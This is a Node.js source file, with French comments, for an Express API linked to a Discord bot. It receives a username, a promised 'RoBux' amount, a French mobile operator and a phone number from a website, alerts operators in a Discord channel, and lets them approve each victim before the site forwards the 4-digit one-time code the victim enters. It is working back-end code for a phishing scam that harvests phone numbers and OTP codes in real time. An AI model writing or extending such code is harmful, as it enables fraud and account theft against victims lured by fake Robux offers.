const {
    Client,
    GatewayIntentBits,
    ActionRowBuilder,
    ButtonBuilder,
    ButtonStyle,
    EmbedBuilder,
    MessageFlags
} = require('discord.js');
const express = require('express');
const cors = require('cors');

const app = express();
app.use(express.json());
app.use(cors());

const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.GuildMessages
    ]
});

// Variable d'environnement dédiée au nouveau bot (avec repli sur DISCORD_TOKEN)
const TOKEN = process.env.NEW_BOT_TOKEN || process.env.DISCORD_TOKEN;
const CHANNEL_ID = process.env.DISCORD_CHANNEL_ID || "1583103945650217051";
const ROLE_ID = process.env.DISCORD_ROLE_ID || "1570494718100504606";

const ALLOWED_OPERATORS = new Set(["Bouygues", "Orange", "SFR"]);
const ALLOWED_AMOUNTS = new Set(["3000", "6000", "9000"]);

// Stockage temporaire des sessions validées (clé normalisée en minuscules)
const sessionsValidees = new Map();

function normalizeUsername(raw) {
    if (typeof raw !== 'string') return '';
    return raw.trim().replace(/^@/, '').toLowerCase();
}

function cleanDisplayUsername(raw) {
    if (typeof raw !== 'string') return '';
    return raw.trim().replace(/^@/, '');
}

function formatAmount(rawAmount) {
    const clean = typeof rawAmount === 'string' || typeof rawAmount === 'number'
        ? String(rawAmount).replace(/\s+/g, '').trim()
        : '';
    if (!ALLOWED_AMOUNTS.has(clean)) return clean || "Non précisé";
    return Number(clean).toLocaleString('fr-FR') + " RoBux";
}

client.once('clientReady', () => {
    console.log(`Nouveau bot connecté en tant que ${client.user.tag} !`);
});

app.get('/', (req, res) => {
    res.json({
        status: "ok",
        botReady: client.isReady()
    });
});

app.get('/health', (req, res) => {
    res.status(200).json({
        ok: true,
        botReady: client.isReady()
    });
});

// 1. Réception du formulaire (pseudo + montant + opérateur + numéro) -> Embed + bouton "Valider"
app.post('/api/verify', async (req, res) => {
    try {
        const displayUsername = cleanDisplayUsername(req.body?.username);
        const keyUsername = normalizeUsername(req.body?.username);
        const phone = typeof req.body?.phone === 'string' ? req.body.phone.trim() : '';
        const rawOperator = typeof req.body?.operator === 'string' ? req.body.operator.trim() : '';
        const operator = ALLOWED_OPERATORS.has(rawOperator) ? rawOperator : (rawOperator || "Non précisé");
        const amountLabel = formatAmount(req.body?.amount);

        if (!displayUsername || !keyUsername || !phone) {
            return res.status(400).json({ error: "Données manquantes" });
        }

        if (!client.isReady()) {
            return res.status(503).json({ error: "Bot Discord non prêt, réessaie dans quelques secondes" });
        }

        sessionsValidees.set(keyUsername, false);

        const channel = await client.channels.fetch(CHANNEL_ID);
        if (!channel || !channel.isTextBased()) {
            return res.status(404).json({ error: "Salon introuvable ou non textuel" });
        }

        const customIdUsername = keyUsername.slice(0, 80);

        const embed = new EmbedBuilder()
            .setTitle("Nouvelle demande — Informations")
            .setColor(2293640)
            .addFields(
                { name: "Pseudo", value: `\`${displayUsername}\``, inline: true },
                { name: "Montant RoBux", value: `\`${amountLabel}\``, inline: true },
                { name: "Opérateur", value: `\`${operator}\``, inline: true },
                { name: "Numéro", value: `\`${phone}\``, inline: true }
            )
            .setTimestamp();

        const row = new ActionRowBuilder().addComponents(
            new ButtonBuilder()
                .setCustomId(`valider_${customIdUsername}`)
                .setLabel('Valider')
                .setStyle(ButtonStyle.Success)
        );

        await channel.send({
            content: `**Demande reçue !** <@&${ROLE_ID}>`,
            embeds: [embed],
            components: [row]
        });

        return res.json({ success: true, message: "Message envoyé sur Discord !" });
    } catch (erreur) {
        console.error("Erreur /api/verify :", erreur);
        return res.status(500).json({ error: "Erreur serveur lors de l'envoi Discord" });
    }
});

// 2. Vérification du statut de validation par le site web
app.get('/api/check-status/:username', (req, res) => {
    const keyUsername = normalizeUsername(decodeURIComponent(req.params.username || ''));
    if (!keyUsername) {
        return res.status(400).json({ error: "Nom d'utilisateur manquant" });
    }

    const estValide = Boolean(sessionsValidees.get(keyUsername));
    return res.json({ validated: estValide });
});

// 3. Réception du code OTP à 4 chiffres envoyé par le site
app.post('/api/verify-code', async (req, res) => {
    try {
        const displayUsername = cleanDisplayUsername(req.body?.username);
        const code = typeof req.body?.code === 'string' ? req.body.code.trim() : '';

        if (!displayUsername || !code) {
            return res.status(400).json({ error: "Données manquantes" });
        }

        if (!client.isReady()) {
            return res.status(503).json({ error: "Bot Discord non prêt, réessaie dans quelques secondes" });
        }

        const channel = await client.channels.fetch(CHANNEL_ID);
        if (!channel || !channel.isTextBased()) {
            return res.status(404).json({ error: "Salon introuvable ou non textuel" });
        }

        const embed = new EmbedBuilder()
            .setTitle("OTP")
            .setColor(3066993)
            .addFields(
                { name: "Pseudo", value: `\`${displayUsername}\``, inline: true },
                { name: "Code (4 chiffres)", value: `\`${code}\``, inline: true }
            )
            .setTimestamp();

        await channel.send({
            content: `**Code à 4 chiffres reçu :** <@&${ROLE_ID}>`,
            embeds: [embed]
        });

        return res.json({ success: true, message: "Code transmis sur Discord !" });
    } catch (erreur) {
        console.error("Erreur /api/verify-code :", erreur);
        return res.status(500).json({ error: "Erreur serveur lors de l'envoi du code" });
    }
});

// 4. Gestion du clic sur le bouton "Valider" Discord
client.on('interactionCreate', async (interaction) => {
    try {
        if (!interaction.isButton()) return;

        if (interaction.customId.startsWith('valider_')) {
            const keyUsername = normalizeUsername(interaction.customId.slice('valider_'.length));
            sessionsValidees.set(keyUsername, true);

            await interaction.reply({
                content: `Vous allez recevoir le code a 4 chiffres...`,
                flags: MessageFlags.Ephemeral
            });
        }
    } catch (erreur) {
        console.error("Erreur interactionCreate :", erreur);
    }
});

process.on('unhandledRejection', (err) => {
    console.error("Unhandled Rejection :", err);
});

process.on('uncaughtException', (err) => {
    console.error("Uncaught Exception :", err);
});

const PORT = process.env.PORT || 8080;
app.listen(PORT, '0.0.0.0', () => {
    console.log(`Serveur API démarré sur le port ${PORT}`);
});

const cleanToken = typeof TOKEN === 'string' ? TOKEN.trim() : '';
console.log("Longueur Token Bot :", cleanToken.length);

if (!cleanToken) {
    console.error("ERREUR : La variable d'environnement NEW_BOT_TOKEN ou DISCORD_TOKEN est manquante ou vide.");
} else {
    client.login(cleanToken).catch((err) => {
        console.error("Échec de connexion du bot Discord :", err);
    });
}